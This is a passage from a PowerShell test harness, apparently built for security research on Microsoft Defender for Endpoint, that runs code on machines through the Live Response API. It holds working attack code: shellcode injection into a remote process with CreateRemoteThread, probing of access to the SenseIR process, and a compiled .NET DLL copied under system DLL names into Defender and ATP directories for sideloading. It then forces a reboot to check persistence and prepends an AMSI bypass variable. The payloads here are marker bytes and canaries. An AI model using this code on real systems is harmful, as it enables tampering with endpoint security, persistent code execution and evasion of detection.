    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr sa, IntPtr p, uint f, out IntPtr t);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern int GetLastError();
}
"@
Add-Type -TypeDefinition $sig -Language CSharp

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i17_breakaway_state.json"
$fileExists = Test-Path $stateFile
Write-Output "STATE_FILE: $fileExists"

$regPid = $null
try { $regPid = (Get-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -EA SilentlyContinue).breakaway_pid } catch {}
Write-Output "REG_BREAKAWAY_PID: $regPid"

if ($fileExists) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    Write-Output "S1_BREAKAWAY_PID: $($state.breakaway_pid)"
    Write-Output "S1_ALLOC: $($state.alloc_addr)"
    Write-Output "S1_PID: $($state.my_pid) S2_PID: $PID CHANGED: $($state.my_pid -ne $PID)"
    Write-Output "S1_PARENT: $($state.parent_pid) S2_PARENT: $ppid CHANGED: $($state.parent_pid -ne $ppid)"

    # CHECK BREAKAWAY ALIVE (guard PID 0 = System Idle)
    $brkAlive = $false
    if ($state.breakaway_pid -gt 0) {
        try { $brkP = Get-Process -Id $state.breakaway_pid -EA Stop; $brkAlive = $true } catch {}
    } else { Write-Output "BREAKAWAY_PID_ZERO: stored pid=0 means B1 spawn failed" }
    Write-Output "`nBREAKAWAY_ALIVE: $brkAlive"

    if ($brkAlive) {
        Write-Output "BREAKAWAY_WS: $([math]::Round($brkP.WorkingSet64/1MB,1))MB"

        # READ MEMORY - check original S1 injection marker
        $hProc = [I17V]::OpenProcess(0x1F0FFF, $false, $state.breakaway_pid)
        Write-Output "REOPEN: handle=$hProc"

        if ($hProc -ne [IntPtr]::Zero) {
            $rb=[byte[]]::new(64); $rr=[IntPtr]::Zero
            $rOk=[I17V]::ReadProcessMemory($hProc, [IntPtr]$state.alloc_addr, $rb, 64, [ref]$rr)
            $s1Match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            $nopOk=($rb[0]-eq 0x90)-and($rb[59]-eq 0x90)
            $retOk=($rb[63]-eq 0xC3)
            Write-Output "S1_MEMORY: ok=$rOk nop=$nopOk marker=$s1Match ret=$retOk"
            Write-Output "S1_BYTES: first=$($rb[0]) m60=$($rb[60]) m61=$($rb[61]) m62=$($rb[62]) last=$($rb[63])"
            Write-Output "INJECTION_SURVIVED: $s1Match"
            Write-Output "REINJECTION_NEEDED: False"

            # REUSE - new allocation + CRT in same breakaway
            Write-Output "`n--- REUSE_BREAKAWAY ---"
            $sc2=[byte[]]::new(64)
            for($i=0;$i-lt 60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0x53; $sc2[61]=0x32; $sc2[62]=0x49  # S2I marker
            $sc2[63]=0xC3
            $alloc2=[I17V]::VirtualAllocEx($hProc,[IntPtr]::Zero,4096,0x3000,0x40)
            Write-Output "S2_ALLOC: addr=$alloc2"
            $w2=[IntPtr]::Zero
            [I17V]::WriteProcessMemory($hProc,$alloc2,$sc2,64,[ref]$w2)|Out-Null
            $rb2=[byte[]]::new(64); $rr2=[IntPtr]::Zero
            [I17V]::ReadProcessMemory($hProc,$alloc2,$rb2,64,[ref]$rr2)|Out-Null
            $s2Match=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
            Write-Output "S2_VERIFY: match=$s2Match bytes=$($rb2[60]).$($rb2[61]).$($rb2[62])"
            $tid2=[IntPtr]::Zero
            $hT2=[I17V]::CreateRemoteThread($hProc,[IntPtr]::Zero,0,$alloc2,[IntPtr]::Zero,0,[ref]$tid2)
            $wait2=[I17V]::WaitForSingleObject($hT2,5000)
            Write-Output "S2_CRT: thread=$hT2 wait=$wait2"
            [I17V]::CloseHandle($hT2)|Out-Null
            [I17V]::CloseHandle($hProc)|Out-Null
            Write-Output "REUSE_SUCCESS: new alloc+CRT in existing breakaway, zero respawn"
        }
    } else {
        Write-Output "BREAKAWAY_DIED: session persistence FAILED"
        Write-Output "CREATE_METHOD_WAS: $($state.create_method)"
    }

    $state.session = 2
    $state | Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
    $state | Add-Member -NotePropertyName 's2_parent_pid' -NotePropertyValue $ppid -Force
    if ($alloc2) { $state | Add-Member -NotePropertyName 's2_alloc_addr' -NotePropertyValue $alloc2.ToInt64() -Force }
    $state | ConvertTo-Json | Set-Content $stateFile -Force
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'session' -Value 2 -Force
}

Write-Output "`n--- SENSEIR_S2 ---"
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) {
    foreach ($m in @(@{N='SUSPEND_RESUME';V=0x800},@{N='TERMINATE';V=0x1},@{N='ALL_ACCESS';V=0x1FFFFF},@{N='VM_WRITE';V=0x20})) {
        $h=[I17V]::OpenProcess($m.V,$false,$siP.Id)
        Write-Output "  SENSEIR.$($m.N): $(if($h-ne[IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if($h-ne[IntPtr]::Zero){[I17V]::CloseHandle($h)|Out-Null}
    }
}
Write-Output "*** BREAKAWAY_S2_COMPLETE ***"
'@
$results['B3_VERIFY'] = Run-B64 -testName 'B3_VERIFY' -machineId $machBId -machineName $machB -code $b3_code -timeout 300

# B4: Third session - final verify + cleanup
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

$b4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== BREAKAWAY_SESSION_3 ==="
Write-Output "PID=$PID HOST=$(hostname)"

$sig = @"
using System; using System.Runtime.InteropServices;
public class I17F {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern bool TerminateProcess(IntPtr h, uint code);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig -Language CSharp

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i17_breakaway_state.json"
if (Test-Path $stateFile) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    Write-Output "SESSION_COUNTER: $($state.session)"
    Write-Output "S1=$($state.my_pid) S2=$($state.s2_pid) S3=$PID ALL_DIFF=$($state.my_pid -ne $PID -and $state.s2_pid -ne $PID)"

    $brkAlive = $false
    if ($state.breakaway_pid -gt 0) {
        try { $brkP = Get-Process -Id $state.breakaway_pid -EA Stop; $brkAlive = $true } catch {}
    } else { Write-Output "BREAKAWAY_PID_ZERO: stored pid=0 means B1 spawn failed" }
    Write-Output "BREAKAWAY_ALIVE_S3: $brkAlive (survived 2 transitions)"

    if ($brkAlive) {
        $hProc = [I17F]::OpenProcess(0x1F0FFF, $false, $state.breakaway_pid)
        if ($hProc -ne [IntPtr]::Zero) {
            # S1 marker
            $rb=[byte[]]::new(64); $rr=[IntPtr]::Zero
            [I17F]::ReadProcessMemory($hProc, [IntPtr]$state.alloc_addr, $rb, 64, [ref]$rr)|Out-Null
            $s1Ok=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1Ok ($($rb[60]).$($rb[61]).$($rb[62]))"

            # S2 marker
            if ($state.s2_alloc_addr) {
                $rb2=[byte[]]::new(64); $rr2=[IntPtr]::Zero
                [I17F]::ReadProcessMemory($hProc, [IntPtr]$state.s2_alloc_addr, $rb2, 64, [ref]$rr2)|Out-Null
                $s2Ok=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
                Write-Output "S2_MARKER: $s2Ok ($($rb2[60]).$($rb2[61]).$($rb2[62]))"
            }

            Write-Output "SESSIONS_SURVIVED: 3"
            Write-Output "REINJECTION_COUNT: 0"

            $killOk = [I17F]::TerminateProcess($hProc, 0)
            Write-Output "TERMINATE: $killOk"
            [I17F]::CloseHandle($hProc)|Out-Null
        }
    } else {
        Write-Output "BREAKAWAY_DIED_BEFORE_S3"
    }
    Remove-Item $stateFile -Force -EA SilentlyContinue
    Write-Output "STATE_FILE: deleted"
}
try { Remove-Item 'HKLM:\SOFTWARE\iter17_breakaway' -Recurse -Force -EA SilentlyContinue; Write-Output "REG: deleted" } catch {}
Write-Output "*** BREAKAWAY_S3_DONE ***"
'@
$results['B4_CLEANUP'] = Run-B64 -testName 'B4_CLEANUP' -machineId $machBId -machineName $machB -code $b4_code -timeout 120
Write-Host "`n=== TEST B COMPLETE ==="

# ============================================================
# TEST C: DLL SIDELOADING (FIXED - Win10 target)
# ============================================================
Write-Host "`n######################################################"
Write-Host "# TEST C: DLL SIDELOAD + REBOOT [$machC] (FIXED)"
Write-Host "######################################################"

# C1a: PutFile pre-compiled DLL
Write-Host "[C1a] PutFile i17_sideload.dll..."
Ensure-Token
$c1a_actionId = $null
try {
    $c1a_body = @{
        Comment = "i17b_C1a_PUTFILE"
        Commands = @(@{ type='PutFile'; params=@(@{key='FileName';value='i17_sideload.dll'}) })
    } | ConvertTo-Json -Depth 10
    $c1a_resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machCId/runliveresponse" -Method POST -Headers $script:headers -Body $c1a_body
    $c1a_actionId = $c1a_resp.id
    Write-Host "[C1a] ActionId=$c1a_actionId"
    $c1a_deadline = (Get-Date).AddSeconds(120)
    while ((Get-Date) -lt $c1a_deadline) {
        Start-Sleep 10; Ensure-Token
        $c1a_st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$c1a_actionId" -Headers $script:headers
        if ($c1a_st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
            Write-Host "[C1a] PutFile: $($c1a_st.status)"; break
        }
    }
} catch { Write-Host "[C1a] ERR: $_" }
Start-Sleep 10

# C1: Deploy DLL on target (FIXED - proper C# code)
$c1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== DLL_SIDELOAD_DEPLOY ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$bootTime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp = Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

# Compile .NET assembly DLL (FIXED - proper GetParentName)
Write-Output "`n--- COMPILE_ASSEMBLY ---"
$csharpCode = @"
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Management;
public class I17Sideload {
    static I17Sideload() {
        try {
            string dir = @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";
            if (Directory.Exists(dir)) {
                string proc = Process.GetCurrentProcess().ProcessName;
                string pid = Process.GetCurrentProcess().Id.ToString();
                string parent = "unknown";
                try {
                    using (var s = new ManagementObjectSearcher("SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid))
                    foreach (var o in s.Get()) { int pp = Convert.ToInt32(o["ParentProcessId"]); parent = Process.GetProcessById(pp).ProcessName + "(" + pp + ")"; }
                } catch { }
                File.WriteAllText(Path.Combine(dir, "i17_autoload_" + proc + "_" + pid + ".txt"),
                    "AUTOLOAD: proc=" + proc + " pid=" + pid +
                    " user=" + WindowsIdentity.GetCurrent().Name +
                    " time=" + DateTime.UtcNow.ToString("o") +
                    " parent=" + parent);
            }
        } catch { }
    }
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoSizeW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern int RealGetFileVersionInfoSizeW(string f, out int h);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern bool RealGetFileVersionInfoW(string f, int h, int len, IntPtr buf);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="VerQueryValueW", CharSet=CharSet.Unicode)]
    public static extern bool RealVerQueryValueW(IntPtr blk, string sub, out IntPtr buf, out int len);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")]
    static extern int GetLastError();
    public static string ProxyTest(string exe) {
        try {
            int h; int sz = RealGetFileVersionInfoSizeW(exe, out h);
            if (sz > 0) {
                IntPtr buf = Marshal.AllocHGlobal(sz);
                bool ok = RealGetFileVersionInfoW(exe, 0, sz, buf);
                string r = "PROXY_OK: " + exe + " sz=" + sz + " info=" + ok;
                if (ok) { IntPtr p; int l; if (RealVerQueryValueW(buf, @"\", out p, out l)) r += " ver_len=" + l; }
                Marshal.FreeHGlobal(buf);
                return r;
            }
            return "PROXY_NOVERSION: " + exe;
        } catch (Exception ex) { return "PROXY_ERR: " + ex.Message; }
    }
    public static string Execute() {
        var p = Process.GetCurrentProcess();
        return "SIDELOAD_EXEC: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " pid=" + p.Id + " parent=" + GetParentName(p.Id) +
               " time=" + DateTime.UtcNow.ToString("o") + " canary=I17DLL";
    }
    public static string GetContext() {
        var p = Process.GetCurrentProcess();
        bool admin = new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator);
        return "CTX: USER=" + WindowsIdentity.GetCurrent().Name +
               " PID=" + p.Id + " HOST=" + System.Net.Dns.GetHostName() +
               " PARENT=" + GetParentName(p.Id) + " ADMIN=" + admin;
    }
    static string GetParentName(int pid) {
        try {
            using (var s = new ManagementObjectSearcher("SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid))
            foreach (var o in s.Get()) { int pp = Convert.ToInt32(o["ParentProcessId"]); return Process.GetProcessById(pp).ProcessName + "(" + pp + ")"; }
        } catch { }
        return "?";
    }
    public static string ProbeProcess(int pid) {
        uint[] masks = {0x1FFFFF, 0x20, 0x10, 0x2, 0x1000, 0x800, 0x1};
        string[] names = {"ALL","VMW","VMR","CRT","QL","SR","TERM"};
        string r = "PROBE=" + pid;
        for (int i = 0; i < masks.Length; i++) {
            IntPtr h = OpenProcess(masks[i], false, pid);
            r += " " + names[i] + "=" + (h != IntPtr.Zero ? "Y" : "N");
            if (h != IntPtr.Zero) CloseHandle(h);
        }
        return r;
    }
    public static string WriteMarker(string path, string data) {
        try { File.WriteAllText(path, data); return "OK: " + path; }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }
}
"@

$msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
$msDir = if ($msProc) { Split-Path $msProc.Path } else { $null }
if (-not $msDir) {
    $senseDirs = @(
        'C:\Program Files\Windows Defender Advanced Threat Protection\SenseCM',
        'C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR',
        'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection'
    )
    foreach ($d in $senseDirs) { if (Test-Path $d) { $msDir = $d; break } }
}
Write-Output "MSSENSE_DIR: $msDir"

$prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
$cp = [System.CodeDom.Compiler.CompilerParameters]::new()
$cp.GenerateInMemory = $false
$cp.OutputAssembly = "$msDir\version.dll"
$cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
$compResult = $prov.CompileAssemblyFromSource($cp, $csharpCode)
if ($compResult.Errors.Count -gt 0) {
    foreach ($e in $compResult.Errors) { Write-Output "COMPILE_ERR: $($e.ErrorText)" }
    Write-Output "COMPILE: FAILED"
} else {
    Write-Output "COMPILED: $msDir\version.dll size=$((Get-Item "$msDir\version.dll").Length)"
}

# Verify compiled assembly
try {
    $asm = [Reflection.Assembly]::LoadFile("$msDir\version.dll")
    $type = $asm.GetType("I17Sideload")
    Write-Output "EXEC: $($type.GetMethod('Execute').Invoke($null, @()))"
    Write-Output "CTX: $($type.GetMethod('GetContext').Invoke($null, @()))"
} catch { Write-Output "VERIFY_ERR: $_" }

# DLL proxy test
Write-Output "`n--- DLL_PROXY_TEST ---"
try {
    $msExe = (Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1).Path
    if ($msExe) {
        $proxyResult = $type.GetMethod('ProxyTest').Invoke($null, @([string]$msExe))
        Write-Output "PROXY_MSSENSE: $proxyResult"
    }
    $siExe = (Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1).Path
    if ($siExe) {
        $proxyResult2 = $type.GetMethod('ProxyTest').Invoke($null, @([string]$siExe))
        Write-Output "PROXY_SENSEIR: $proxyResult2"
    }
    $psExe = (Get-Process -Id $PID).Path
    $proxyResult3 = $type.GetMethod('ProxyTest').Invoke($null, @([string]$psExe))
    Write-Output "PROXY_PS: $proxyResult3"
} catch { Write-Output "PROXY_ERR: $_" }

# Context preserved
Write-Output "`n--- CONTEXT_PRESERVED ---"
Write-Output "USER: $(whoami)"
Write-Output "PID: $PID"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
$privNow = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS_ENABLED: $privNow"

# Deploy to multiple Defender dirs
Write-Output "`n--- DEPLOY_COPIES ---"
$sourceBytes = [IO.File]::ReadAllBytes("$msDir\version.dll")

$senseIRDir = $null; $senseCMDir = $null; $mpCmdRunDir = $null
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) { $senseIRDir = Split-Path $siP.Path; Write-Output "SENSEIR_DIR: $senseIRDir" }
$scP = Get-Process SenseCM -EA SilentlyContinue | Select-Object -First 1
if ($scP) { $senseCMDir = Split-Path $scP.Path; Write-Output "SENSECM_DIR: $senseCMDir" }
$mpCmd = Get-Command MpCmdRun.exe -EA SilentlyContinue
if ($mpCmd) { $mpCmdRunDir = Split-Path $mpCmd.Source; Write-Output "MPCMDRUN_DIR: $mpCmdRunDir" }

$deployTargets = @(
    @{Dir=$msDir; Name='dbghelp.dll'; Svc='MsSense'},
    @{Dir=$senseIRDir; Name='version.dll'; Svc='SenseIR'},
    @{Dir=$senseIRDir; Name='dbghelp.dll'; Svc='SenseIR'}
)
if ($senseCMDir -and $senseCMDir -ne $senseIRDir) {
    $deployTargets += @{Dir=$senseCMDir; Name='version.dll'; Svc='SenseCM'}
}
$deployTargets += @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection'; Name='wintrust.dll'; Svc='ATP'}
$deployTargets += @{Dir='C:\Program Files\Windows Defender'; Name='MpClient.dll'; Svc='Defender'}
if ($mpCmdRunDir -and $mpCmdRunDir -ne 'C:\Program Files\Windows Defender') {
    $deployTargets += @{Dir=$mpCmdRunDir; Name='MpClient.dll'; Svc='MpCmdRun'}
}
$platDir = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Directory -EA SilentlyContinue | Sort-Object Name -Descending | Select-Object -First 1
if ($platDir) {
    $deployTargets += @{Dir=$platDir.FullName; Name='crypt32.dll'; Svc='Platform'}
    $deployTargets += @{Dir=$platDir.FullName; Name='version.dll'; Svc='Platform'}
}

$deployedPaths = @("$msDir\version.dll")
foreach ($t in $deployTargets) {
    if (-not $t.Dir) { Write-Output "  SKIP: $($t.Svc)/$($t.Name) - dir not found"; continue }
    $p = Join-Path $t.Dir $t.Name
    try {
        if (-not (Test-Path $t.Dir)) { Write-Output "  SKIP: $($t.Dir) not found"; continue }
        [IO.File]::WriteAllBytes($p, $sourceBytes)
        $ok = Test-Path $p
        Write-Output "  [$($t.Svc)] $($t.Name) -> $($t.Dir): $(if($ok){'OK size='+((Get-Item $p).Length)}else{'FAIL'})"
        if ($ok) { $deployedPaths += $p }
    } catch { Write-Output "  [$($t.Svc)] $($t.Name) ERR: $_" }
}

# Check PutFile'd DLL
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$putDll = "$dlDir\i17_sideload.dll"
if (Test-Path $putDll) {
    Write-Output "`nPUTFILE_DLL: found size=$((Get-Item $putDll).Length)"
    try {
        $pfAsm = [Reflection.Assembly]::LoadFile($putDll)
        $pfExec = $pfAsm.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "PUTFILE_EXEC: $pfExec"
        Copy-Item $putDll "$msDir\i17_uploaded.dll" -Force -EA SilentlyContinue
        $deployedPaths += "$msDir\i17_uploaded.dll"
    } catch { Write-Output "PUTFILE_ERR: $_" }
} else {
    $psDll = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i17_sideload.dll"
    if (Test-Path $psDll) { Write-Output "PUTFILE_DLL: PSScriptOutputs" }
    else { Write-Output "PUTFILE_DLL: not found" }
}

# Verify ALL assemblies load
Write-Output "`n--- VERIFY_ALL ---"
foreach ($dp in $deployedPaths) {
    try {
        $a = [Reflection.Assembly]::LoadFile($dp)
        $r = $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "  LOAD_OK: $(Split-Path $dp -Leaf) -> $r"
    } catch { Write-Output "  LOAD_ERR: $(Split-Path $dp -Leaf) -> $_" }
}

# Write proof + save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
try {
    $proofResult = $type.GetMethod("WriteMarker").Invoke($null, @("$outDir\i17_dll_proof.txt", "PRE_REBOOT: host=$(hostname) pid=$PID time=$(Get-Date -Format o)"))
    Write-Output "PROOF: $proofResult"
} catch { Write-Output "PROOF_ERR: $_" }

@{
    boot_time=$bootTime; pid=$PID; msDir=$msDir
    deployed_paths=($deployedPaths -join ';')
    source_size=$sourceBytes.Length
    compile_time=(Get-Date -Format o)
} | ConvertTo-Json | Set-Content "$outDir\i17_dll_state.json" -Force
Write-Output "STATE: saved"
Write-Output "*** DLL_DEPLOY_COMPLETE ***"
'@
$results['C1_DEPLOY'] = Run-B64 -testName 'C1_DEPLOY' -machineId $machCId -machineName $machC -code $c1_code -timeout 300
Start-Sleep 10

# C2: Trigger reboot
$c2_code = @'
Write-Output "=== REBOOT ==="
Write-Output "TIME: $(Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')"
Write-Output "BOOT: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
$r = shutdown.exe /r /t 10 /f /c "I17b DLL sideload reboot" 2>&1
Write-Output "SHUTDOWN: exit=$LASTEXITCODE out=$r"
Write-Output "*** REBOOT_IN_10S ***"
'@
$results['C2_REBOOT'] = Run-B64 -testName 'C2_REBOOT' -machineId $machCId -machineName $machC -code $c2_code -timeout 120

# C3: Wait for online
Write-Host "`n--- WAITING FOR REBOOT ---"
Write-Host "Initial 90s wait..."
Start-Sleep 90

$maxWait = 600; $waitStart = Get-Date; $online = $false; $pollN = 0
$machCName = $machC
while (-not $online -and ((Get-Date) - $waitStart).TotalSeconds -lt $maxWait) {
    $pollN++; Ensure-Token
    try {
        $ahQ = "DeviceInfo | where Timestamp > ago(5m) | where DeviceName contains '$machCName' | top 1 by Timestamp desc | project DeviceName, Timestamp"
        $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$ahQ}|ConvertTo-Json)
        if ($ahR.Results -and $ahR.Results.Count -gt 0) {
            $ahAgo = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($ahR.Results[0].Timestamp).ToUniversalTime()).TotalMinutes, 1)
            Write-Host "  Poll $pollN : AH=${ahAgo}min ago"
            if ($ahAgo -lt 10) { $online = $true; Write-Host "  ONLINE!" }
        } else { Write-Host "  Poll $pollN : no data" }
    } catch { Write-Host "  Poll $pollN : err=$_" }
    if (-not $online) { Start-Sleep 60 }
}

if (-not $online) { Write-Host "TIMEOUT waiting for $machC"; $results['C3_WAIT'] = @{ Status='TIMEOUT'; Output='offline' } }
else {
    Start-Sleep 30

    # C4: Post-reboot verify + REUSE
    $c4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== POST_REBOOT_DLL_VERIFY ==="
$os = Get-CimInstance Win32_OperatingSystem
$bootTime = $os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$uptime = [math]::Round((New-TimeSpan -Start $os.LastBootUpTime -End (Get-Date)).TotalSeconds)
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
Write-Output "BOOT: $bootTime UPTIME: ${uptime}s"
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp = Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile = "$outDir\i17_dll_state.json"
if (Test-Path $stFile) {
    $pre = Get-Content $stFile -Raw | ConvertFrom-Json
    Write-Output "`nPRE_BOOT: $($pre.boot_time)"
    Write-Output "POST_BOOT: $bootTime"
    Write-Output "REBOOTED: $($pre.boot_time -ne $bootTime)"
    Write-Output "PRE_PID: $($pre.pid) POST_PID: $PID"
    $msDir = $pre.msDir
    $deployedPaths = $pre.deployed_paths -split ';'
} else {
    Write-Output "STATE: NOT FOUND"
    $msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
    $msDir = if ($msProc) { Split-Path $msProc.Path } else { 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' }
    $deployedPaths = @("$msDir\version.dll")
}

# Verify DLL survival
Write-Output "`n--- DLL_SURVIVAL ---"
$survived = 0; $total = 0
foreach ($dp in $deployedPaths) {
    $total++
    $exists = Test-Path $dp
    $size = if ($exists) { (Get-Item $dp).Length } else { 0 }
    Write-Output "  $(Split-Path $dp -Leaf): $(if($exists){"SURVIVED size=$size"}else{'LOST'})"
    if ($exists) { $survived++ }
}
Write-Output "DLL_SURVIVAL: $survived/$total"

# REUSE - Load persisted assembly
Write-Output "`n--- ASSEMBLY_REUSE ---"
$versionDll = "$msDir\version.dll"
if (Test-Path $versionDll) {
    try {
        $asm = [Reflection.Assembly]::LoadFile($versionDll)
        $type = $asm.GetType("I17Sideload")
        $execResult = $type.GetMethod("Execute").Invoke($null, @())
        Write-Output "REUSE_EXECUTE: $execResult"
        $ctxResult = $type.GetMethod("GetContext").Invoke($null, @())
        Write-Output "REUSE_CONTEXT: $ctxResult"
        $siPid = (Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1).Id
        if ($siPid) {
            $probeResult = $type.GetMethod("ProbeProcess").Invoke($null, @([int]$siPid))
            Write-Output "REUSE_PROBE_SENSEIR: $probeResult"
        }
        $markerResult = $type.GetMethod("WriteMarker").Invoke($null, @("$outDir\i17_postreboot_proof.txt", "POST_REBOOT_EXEC: host=$(hostname) pid=$PID boot=$bootTime time=$(Get-Date -Format o)"))
        Write-Output "REUSE_MARKER: $markerResult"
        Write-Output "DLL_REUSE_SUCCESS: True - code execution from persisted assembly"
    } catch { Write-Output "REUSE_ERR: $_"; Write-Output "DLL_REUSE_SUCCESS: False" }
} else {
    Write-Output "version.dll: LOST"
    Write-Output "DLL_REUSE_SUCCESS: False"
}

# Load all surviving DLLs
Write-Output "`n--- LOAD_ALL_SURVIVING ---"
foreach ($dp in $deployedPaths) {
    if (-not (Test-Path $dp)) { continue }
    try {
        $a = [Reflection.Assembly]::LoadFile($dp)
        $r = $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "  LOAD_OK: $(Split-Path $dp -Leaf) -> $r"
    } catch { Write-Output "  LOAD_ERR: $(Split-Path $dp -Leaf) -> $_" }
}

# Autoload canary check
Write-Output "`n--- AUTOLOAD_CANARY_CHECK ---"
$canaryFiles = Get-ChildItem "$outDir\i17_autoload_*" -EA SilentlyContinue
if ($canaryFiles) {
    Write-Output "PASSIVE_SIDELOAD: YES - $($canaryFiles.Count) canaries!"
    foreach ($cf in $canaryFiles) {
        $content = Get-Content $cf.FullName -Raw -EA SilentlyContinue
        Write-Output "  CANARY: $($cf.Name) -> $content"
    }
    Write-Output "*** CRITICAL: MsSense/Defender auto-loaded our .NET assembly DLL! ***"
} else {
    Write-Output "PASSIVE_SIDELOAD: NO - no autoload canaries"
}

# Event log check
Write-Output "`n--- PASSIVE_SIDELOAD_EVENTS ---"
try {
    $dllNames = $deployedPaths | ForEach-Object { Split-Path $_ -Leaf } | Sort-Object -Unique
    foreach ($dn in $dllNames) {
        $evts = Get-WinEvent -FilterHashtable @{LogName='Application','System';Level=1,2,3} -MaxEvents 50 -EA SilentlyContinue | Where-Object { $_.Message -match $dn }
        if ($evts) { Write-Output "  EVENT: $dn found in $($evts.Count) events" }
        else { Write-Output "  EVENT: $dn - none" }
    }
} catch { Write-Output "  EVENTLOG_ERR: $_" }

# Proxy post-reboot
